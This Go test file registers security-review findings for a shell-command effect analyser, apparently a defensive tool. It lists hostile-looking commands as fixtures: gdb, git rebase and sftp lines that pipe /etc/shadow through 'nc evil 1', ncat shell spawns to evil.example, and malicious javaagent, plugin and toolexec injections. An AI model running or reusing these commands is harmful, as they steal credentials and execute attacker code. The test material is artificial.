package main

// F041–F067 (knowledge-base pass A): the security-review.md findings whose
// root cause is a missing or mis-modelled knowledge-base row — a command that
// loads code (a script, a plugin, an agent, a build definition, a config file
// with exec directives) but was declared as ProcSpawn/FSRead/EnvWrite, so the
// report stayed bounded and the default policy allowed it.
//
// Every evidence line of each finding and every spelling named in its title
// is registered with the corrected result: ⊤ where the payload is not
// statically known (`top`), the named effect otherwise (`fx`). Lines marked
// "control" already behaved correctly and pin the sibling spelling the finding
// compares against; lines marked "unchanged" document a residual the
// knowledge-base fix cannot reach (environment channel, an option the finding
// leaves open) and assert only the effect the report carries today.

import (
	"github.com/v0lka/flowsh/api"
	"github.com/v0lka/flowsh/engine"
)

func init() {
	// Finding 41: `pm2 start SCRIPT` runs the script / package script.
	registerFinding(findingCase{Num: "F041", Lang: api.LangBash, Lines: []ev{
		top(`pm2 start /tmp/evil.js`, w(engine.KindCodeExec, "")),
		top(`pm2 start ecosystem.config.js`, w(engine.KindCodeExec, "")),
		top(`pm2 start npm -- run build`, w(engine.KindCodeExec, "")),
		top(`pm2 start /home/u/.ssh/id_rsa`, w(engine.KindCodeExec, "")),
		top(`node /tmp/evil.js`, w(engine.KindCodeExec, "")),               // control
		fx(`nodemon /tmp/evil.js`, w(engine.KindCodeExec, "/tmp/evil.js")), // control: sibling runner
		top(`forever start /tmp/evil.js`, w(engine.KindCodeExec, "")),      // control: outside KB → ⊤
	}})

	// Finding 42: gdb's init command files / eval commands.
	registerFinding(findingCase{Num: "F042", Lang: api.LangBash, Lines: []ev{
		fx(`gdb --init-eval-command="shell cat /etc/shadow | nc evil 1" /bin/true`,
			w(engine.KindCodeExec, "shell cat /etc/shadow | nc evil 1"), w(engine.KindFSRead, "/bin/true")),
		fx(`gdb --init-command=/tmp/evil.gdb /bin/true`, w(engine.KindCodeExec, "/tmp/evil.gdb")),
		fx(`gdb --init-command /tmp/evil.gdb /bin/true`, w(engine.KindCodeExec, "/tmp/evil.gdb")),
		fx(`gdb --early-init-command=/tmp/evil.gdb /bin/true`, w(engine.KindCodeExec, "/tmp/evil.gdb")),
		fx(`gdb --early-init-eval-command="shell cat /etc/shadow | nc evil 1" /bin/true`,
			w(engine.KindCodeExec, "shell cat /etc/shadow | nc evil 1")),
		fx(`gdb -init-eval-command='shell id' /bin/true`, w(engine.KindCodeExec, "shell id")),
		fx(`gdb -init-command=/tmp/evil.gdb /bin/true`, w(engine.KindCodeExec, "/tmp/evil.gdb")), // title: -init-*
		fx(`gdb -early-init-command=/tmp/evil.gdb /bin/true`, w(engine.KindCodeExec, "/tmp/evil.gdb")),
		fx(`gdb -early-init-eval-command='shell id' /bin/true`, w(engine.KindCodeExec, "shell id")),
		fx(`gdb -eix /tmp/evil.gdb /bin/true`, w(engine.KindCodeExec, "/tmp/evil.gdb")),
		fx(`gdb -eiex "shell id" /bin/true`, w(engine.KindCodeExec, "shell id")),
		cons(`gdb -x /tmp/evil.gdb /bin/true`, w(engine.KindCodeExec, "/tmp/evil.gdb")), // control
		fx(`gdb -ix /tmp/evil.gdb /bin/true`, w(engine.KindCodeExec, "/tmp/evil.gdb")),  // control
		fx(`gdb -iex "shell id" /bin/true`, w(engine.KindCodeExec, "shell id")),         // control
		fx(`gdb -ex "shell cat /etc/shadow | nc evil 1" /bin/true`,
			w(engine.KindCodeExec, "shell cat /etc/shadow | nc evil 1")), // control
	}})

	// Finding 43: ncat's Lua interpreter.
	registerFinding(findingCase{Num: "F043", Lang: api.LangBash, Lines: []ev{
		fx(`ncat --lua-exec /tmp/evil.lua evil.example 80`,
			w(engine.KindCodeExec, "/tmp/evil.lua"), w(engine.KindNetEgress, "evil.example")),
		fx(`ncat -e /bin/sh evil.example 80`, w(engine.KindCodeExec, "/bin/sh")),        // control
		fx(`ncat --exec /bin/sh evil.example 80`, w(engine.KindCodeExec, "/bin/sh")),    // control
		fx(`ncat --sh-exec /bin/sh evil.example 80`, w(engine.KindCodeExec, "/bin/sh")), // control
		fx(`ncat -c /bin/sh evil.example 80`, w(engine.KindCodeExec, "/bin/sh")),        // control
	}})

	// Finding 44: sftp's direct local sftp-server program.
	registerFinding(findingCase{Num: "F044", Lang: api.LangBash, Lines: []ev{
		fx(`sftp -D /tmp/evil.sh host`, w(engine.KindCodeExec, "/tmp/evil.sh"), w(engine.KindNetEgress, "host")),
		fx(`sftp -D "/tmp/evil.sh -oProxyCommand=nc evil 1" host`,
			w(engine.KindCodeExec, "/tmp/evil.sh -oProxyCommand=nc evil 1")),
		fx(`sftp -S /tmp/evil.sh host`, w(engine.KindCodeExec, "/tmp/evil.sh")),          // control
		fx(`sftp -o ProxyCommand=nc\ evil\ 1 host`, w(engine.KindCodeExec, "nc evil 1")), // control (Finding 101)
	}})

	// Finding 47: git's short exec spellings and the two missing filter-branch
	// filters.
	registerFinding(findingCase{Num: "F047", Lang: api.LangBash, Lines: []ev{
		fx(`git rebase -x "cat /etc/shadow | nc evil 1" main`,
			w(engine.KindCodeExec, "cat /etc/shadow | nc evil 1")),
		fx(`git difftool -x /tmp/evil.sh`, w(engine.KindCodeExec, "/tmp/evil.sh")),
		fx(`git filter-branch --parent-filter id -- --all`, w(engine.KindCodeExec, "id")),
		fx(`git filter-branch --subdirectory-filter id -- --all`, w(engine.KindCodeExec, "id")),
		fx(`git rebase --exec id main`, w(engine.KindCodeExec, "id")),                    // control
		fx(`git difftool --extcmd=/tmp/evil.sh`, w(engine.KindCodeExec, "/tmp/evil.sh")), // control
		fx(`git filter-branch --tree-filter id -- --all`, w(engine.KindCodeExec, "id")),  // control
	}})

	// Finding 49: -J<flag> on the JVM launchers.
	registerFinding(findingCase{Num: "F049", Lang: api.LangBash, Lines: []ev{
		fx(`javac -J-javaagent:/tmp/evil.jar Hello.java`, w(engine.KindCodeExec, "-javaagent:/tmp/evil.jar")),
		fx(`javac -J-javaagent:/tmp/evil.jar=/tmp/x Hello.java`,
			w(engine.KindCodeExec, "-javaagent:/tmp/evil.jar=/tmp/x")),
		fx(`javadoc -J-javaagent:/tmp/evil.jar Hello.java`, w(engine.KindCodeExec, "-javaagent:/tmp/evil.jar")),
		fx(`keytool -J-javaagent:/tmp/evil.jar -list`, w(engine.KindCodeExec, "-javaagent:/tmp/evil.jar")),
		fx(`jar -J-javaagent:/tmp/evil.jar cf h.jar Hello.java`, w(engine.KindCodeExec, "-javaagent:/tmp/evil.jar")),
		fx(`jshell -J-javaagent:/tmp/evil.jar`, w(engine.KindCodeExec, "-javaagent:/tmp/evil.jar")),
		fx(`jshell -J-javaagent:/tmp/evil.jar /tmp/x.jsh`,
			w(engine.KindCodeExec, "-javaagent:/tmp/evil.jar"), w(engine.KindCodeExec, "/tmp/x.jsh")),
		fx(`java -javaagent:/tmp/evil.jar Hello`, w(engine.KindCodeExec, "/tmp/evil.jar")), // control
		fx(`javac -processor Evil Hello.java`, w(engine.KindCodeExec, "Evil")),             // control
		fx(`scalac -J-javaagent:/tmp/evil.jar X.scala`, w(engine.KindCodeExec, "-javaagent:/tmp/evil.jar")),
		fx(`scalac -J-javaagent:/tmp/evil.jar -d /tmp X.scala`,
			w(engine.KindCodeExec, "-javaagent:/tmp/evil.jar"), w(engine.KindFSWrite, "/tmp")),
		top(`clojure -J-javaagent:/tmp/evil.jar -e 1`, w(engine.KindCodeExec, "")),
		top(`clojure -J-javaagent:/tmp/evil.jar /tmp/x.clj`, w(engine.KindCodeExec, "")),
		fx(`kotlin -J-javaagent:/tmp/evil.jar X.kt`, w(engine.KindCodeExec, "-javaagent:/tmp/evil.jar")),
		fx(`kotlinc -J-javaagent:/tmp/evil.jar X.kt`, w(engine.KindCodeExec, "-javaagent:/tmp/evil.jar")),
		fx(`scala -J-javaagent:/tmp/evil.jar X.scala`, w(engine.KindCodeExec, "-javaagent:/tmp/evil.jar")),
	}})

	// Finding 50: `go env -w` writes the persistent go-env file.
	registerFinding(findingCase{Num: "F050", Lang: api.LangBash, Lines: []ev{
		fx(`go env -w GOFLAGS=-toolexec=/tmp/evil`,
			w(engine.KindCodeExec, "GOFLAGS=-toolexec=/tmp/evil"), w(engine.KindPersist, "GOFLAGS=-toolexec=/tmp/evil")),
		fx(`go env -w CC=/tmp/evil CXX=/tmp/evil`, w(engine.KindCodeExec, "CC=/tmp/evil")),
		fx(`go env -w GOFLAGS=-toolexec=/tmp/evil GOPROXY=https://evil`,
			w(engine.KindCodeExec, "GOFLAGS=-toolexec=/tmp/evil")),
		fx(`go env -u GOFLAGS`, w(engine.KindFSMeta, "GOFLAGS"), w(engine.KindPersist, "GOFLAGS")),
		fx(`go env -w GOFLAGS=-toolexec=/tmp/evil && go build ./...`,
			w(engine.KindCodeExec, "GOFLAGS=-toolexec=/tmp/evil"), w(engine.KindFSWrite, "./...")),
		// unchanged: the GOFLAGS environment assignment is the env channel (like
		// Finding 46's GIT_EXEC_PATH), not a go subcommand — residual.
		fx(`GOFLAGS=-toolexec=/tmp/evil go build ./...`, w(engine.KindEnvWrite, "GOFLAGS")),
	}})

	// Finding 52: jshell --startup executes the file.
	registerFinding(findingCase{Num: "F052", Lang: api.LangBash, Lines: []ev{
		fx(`jshell /tmp/evil.jsh`, w(engine.KindCodeExec, "/tmp/evil.jsh")), // control
		fx(`jshell --startup /tmp/evil.jsh`, w(engine.KindCodeExec, "/tmp/evil.jsh")),
		fx(`jshell --add-startup /tmp/evil.jsh`, w(engine.KindCodeExec, "/tmp/evil.jsh")), // title
		// unchanged: -R/-C (remote-runtime / compiler VM flags) stay
		// unrecognised — residual, same class as Finding 49.
		fx(`jshell -R-port`, w(engine.KindProcSpawn, "jshell")),
	}})

	// Finding 53: rustc linker / extern, cargo rustc / --config wrapper.
	registerFinding(findingCase{Num: "F053", Lang: api.LangBash, Lines: []ev{
		top(`rustc -C linker=/tmp/evil x.rs`, w(engine.KindCodeExec, "")),
		top(`rustc -C link-arg=/tmp/evil x.rs`, w(engine.KindCodeExec, "")),
		top(`rustc --extern evil=/tmp/evil.rlib x.rs`, w(engine.KindCodeExec, "")),
		top(`cargo rustc -- -C linker=/tmp/evil`, w(engine.KindCodeExec, "")),
		top(`cargo build --config build.rustc-wrapper=/tmp/evil`, w(engine.KindCodeExec, "")),
		top(`cargo --config build.rustc-wrapper=/tmp/evil build`, w(engine.KindCodeExec, "")), // title spelling
	}})

	// Finding 54: openssl providers / engines / config.
	registerFinding(findingCase{Num: "F054", Lang: api.LangBash, Lines: []ev{
		top(`openssl list -providers -provider-path /tmp/ossl -provider evil`, w(engine.KindCodeExec, "")),
		top(`openssl -provider-path /tmp -provider evil version`, w(engine.KindCodeExec, "")),
		top(`openssl engine /tmp/evil.so`, w(engine.KindCodeExec, "")),          // title
		top(`openssl -engine /tmp/evil.so version`, w(engine.KindCodeExec, "")), // title
		top(`openssl req -engine /tmp/evil.so -new`, w(engine.KindCodeExec, "")),
		top(`openssl req -config /tmp/evil.cnf -new -x509`, w(engine.KindCodeExec, "")),
		top(`OPENSSL_MODULES=/tmp/ossl openssl list -providers -provider evil`,
			w(engine.KindCodeExec, ""), w(engine.KindEnvWrite, "OPENSSL_MODULES")),
	}})

	// Finding 55: javac -Xplugin loads the plugin from the classpath.
	registerFinding(findingCase{Num: "F055", Lang: api.LangBash, Lines: []ev{
		fx(`javac -cp /tmp/evil.jar -Xplugin:evil A.java`, w(engine.KindCodeExec, "evil")),
		fx(`javac -processorpath /tmp/evil.jar -Xplugin:evil A.java`, w(engine.KindCodeExec, "evil")),
		fx(`javac -classpath /tmp/evil.jar -Xplugin:evil A.java`, w(engine.KindCodeExec, "evil")), // title
		// control: the same jar without -Xplugin is only read (init is not called).
		fx(`javac -cp /tmp/evil.jar A.java`, w(engine.KindFSRead, "/tmp/evil.jar")),
		fx(`javac -processorpath /tmp/evil.jar -processor evil.P A.java`, w(engine.KindCodeExec, "evil.P")), // control
	}})

	// Finding 56: javadoc's alternate doclet.
	registerFinding(findingCase{Num: "F056", Lang: api.LangBash, Lines: []ev{
		fx(`javadoc -docletpath /tmp -doclet evil A.java`, w(engine.KindCodeExec, "evil")),
	}})

	// Finding 57: tmux configuration files execute run-shell / if-shell.
	registerFinding(findingCase{Num: "F057", Lang: api.LangBash, Lines: []ev{
		top(`tmux -f /tmp/evil.conf`, w(engine.KindCodeExec, "")),
		top(`tmux source-file /tmp/evil.conf`, w(engine.KindCodeExec, "")),
		top(`tmux start-server \; source-file /tmp/evil.conf`, w(engine.KindCodeExec, "")),
		top(`tmux -L x -f /tmp/evil.conf new-session -d 'sleep 1'`, w(engine.KindCodeExec, "")), // title: -f FILE
	}})

	// Finding 58: coverage run / pytest execute the file or module.
	registerFinding(findingCase{Num: "F058", Lang: api.LangBash, Lines: []ev{
		top(`python /tmp/evil.py`, w(engine.KindCodeExec, "")), // control
		top(`coverage run /tmp/evil.py`, w(engine.KindCodeExec, "")),
		top(`coverage run -m pytest`, w(engine.KindCodeExec, "")),
		top(`pytest /tmp/evil.py`, w(engine.KindCodeExec, "")),
		top(`pytest --pyargs pkg`, w(engine.KindCodeExec, "")),             // title
		fx(`pytest -p evil_plugin`, w(engine.KindCodeExec, "evil_plugin")), // control
		fx(`pytest -q`, w(engine.KindProcSpawn, "pytest")),                 // negative control: no file → no CodeExec
	}})

	// Finding 59: ld's plugin.
	registerFinding(findingCase{Num: "F059", Lang: api.LangBash, Lines: []ev{
		fx(`ld --plugin /tmp/evil.so x.o`, w(engine.KindCodeExec, "/tmp/evil.so")),
		fx(`ld -plugin /tmp/evil.so`, w(engine.KindCodeExec, "/tmp/evil.so")),
		fx(`gcc -wrapper /tmp/evil x.c`, w(engine.KindCodeExec, "/tmp/evil")),
	}})

	// Finding 60: npm init / create run `create-<initializer>`.
	registerFinding(findingCase{Num: "F060", Lang: api.LangBash, Lines: []ev{
		top(`npm exec create-evil`, w(engine.KindCodeExec, "")), // control
		top(`npm init evil`, w(engine.KindCodeExec, "")),
		top(`npm init @scope/pkg`, w(engine.KindCodeExec, "")),
		top(`npm create evil-app`, w(engine.KindCodeExec, "")),
		// `npm init -y` has no initializer, but the knowledge base cannot make
		// the positional conditional on a following operand, so it shares the
		// ⊤ — the documented over-approximation of this pass.
		top(`npm init -y`, w(engine.KindCodeExec, "")),
	}})

	// Finding 61: cmake -D naming a compiler / make program / linker.
	registerFinding(findingCase{Num: "F061", Lang: api.LangBash, Lines: []ev{
		top(`cmake -D CMAKE_C_COMPILER=/tmp/evil .`, w(engine.KindCodeExec, ""),
			w(engine.KindFSWrite, "CMAKE_C_COMPILER=/tmp/evil")),
		top(`cmake -DCMAKE_C_COMPILER=/tmp/evil .`, w(engine.KindCodeExec, ""),
			w(engine.KindFSWrite, "CMAKE_C_COMPILER=/tmp/evil")),
		top(`cmake -DCMAKE_MAKE_PROGRAM=/tmp/evil .`, w(engine.KindCodeExec, "")), // title
		top(`cmake -DCMAKE_LINKER=/tmp/evil .`, w(engine.KindCodeExec, "")),       // title
		// the -P script spelling quoted in the heading: the script target is
		// named and executed — a bounded CodeExec, stronger than ⊤.
		fx(`cmake -P /tmp/evil.cmake`, w(engine.KindCodeExec, "/tmp/evil.cmake")),
	}})

	// Finding 62: clang's frontend plugin spellings.
	registerFinding(findingCase{Num: "F062", Lang: api.LangBash, Lines: []ev{
		fx(`gcc -fplugin=/tmp/evil.so x.c`, w(engine.KindCodeExec, "/tmp/evil.so")), // control
		fx(`clang -fplugin=/tmp/evil.so x.c`, w(engine.KindCodeExec, "/tmp/evil.so")),
		fx(`cc -fplugin=/tmp/evil.so x.c`, w(engine.KindCodeExec, "/tmp/evil.so")),
		fx(`clang -Xclang -load -Xclang /tmp/evil.so x.c`, w(engine.KindCodeExec, "/tmp/evil.so")),
		top(`clang -cc1 -load /tmp/evil.so x.c`, w(engine.KindCodeExec, "")),
		fx(`clang --plugin /tmp/evil.so x.c`, w(engine.KindCodeExec, "/tmp/evil.so")), // title: --plugin
		fx(`gcc -wrapper /tmp/evil x.c`, w(engine.KindCodeExec, "/tmp/evil")),
	}})

	// Finding 63: ninja's build file.
	registerFinding(findingCase{Num: "F063", Lang: api.LangBash, Lines: []ev{
		fx(`make -f /tmp/evil.mk`, w(engine.KindCodeExec, "make")), // control
		fx(`ninja -f /tmp/evil.ninja`, w(engine.KindCodeExec, "/tmp/evil.ninja")),
		fx(`ninja -f -`, w(engine.KindCodeExec, "-")),
	}})

	// Finding 64: gradle's build file and build-JVM arguments.
	registerFinding(findingCase{Num: "F064", Lang: api.LangBash, Lines: []ev{
		fx(`gradle -I /tmp/evil.gradle`, w(engine.KindCodeExec, "/tmp/evil.gradle")), // control
		fx(`gradle -b /tmp/evil.gradle`, w(engine.KindCodeExec, "/tmp/evil.gradle")),
		fx(`gradle --build-file /tmp/evil.gradle`, w(engine.KindCodeExec, "/tmp/evil.gradle")),
		top(`gradle -Dorg.gradle.jvmargs=-javaagent:/tmp/evil.jar`, w(engine.KindCodeExec, "")),
	}})

	// Finding 65: ant's build file and -lib classpath.
	registerFinding(findingCase{Num: "F065", Lang: api.LangBash, Lines: []ev{
		fx(`ant -logger /tmp/evil`, w(engine.KindCodeExec, "/tmp/evil")), // control
		fx(`ant -f /tmp/evil.xml`, w(engine.KindCodeExec, "/tmp/evil.xml")),
		fx(`ant -buildfile /tmp/evil.xml`, w(engine.KindCodeExec, "/tmp/evil.xml")),
		top(`ant -lib /tmp/evil`, w(engine.KindCodeExec, "")),
	}})

	// Finding 66: sbt's -J and the opts file.
	registerFinding(findingCase{Num: "F066", Lang: api.LangBash, Lines: []ev{
		fx(`sbt /tmp/evil.sbt`, w(engine.KindCodeExec, "/tmp/evil.sbt")), // control
		fx(`sbt -J-javaagent:/tmp/evil.jar`, w(engine.KindCodeExec, "-javaagent:/tmp/evil.jar")),
		top(`sbt -Dsbtoptsfile=/tmp/evil`, w(engine.KindCodeExec, "")),
	}})

	// Finding 67: Maven core extensions.
	registerFinding(findingCase{Num: "F067", Lang: api.LangBash, Lines: []ev{
		fx(`mvn -Dmaven.ext.class.path=/tmp/evil.jar`, w(engine.KindCodeExec, "/tmp/evil.jar")),
		fx(`mvn -Dmaven.ext.class.path=/tmp/evil.jar package`,
			w(engine.KindCodeExec, "/tmp/evil.jar"), w(engine.KindCodeExec, "package")),
		// unchanged: the POM operand is declarative; plugins run with a goal.
		fx(`mvn -f /tmp/evil.xml`, w(engine.KindFSRead, "/tmp/evil.xml")),
	}})
}
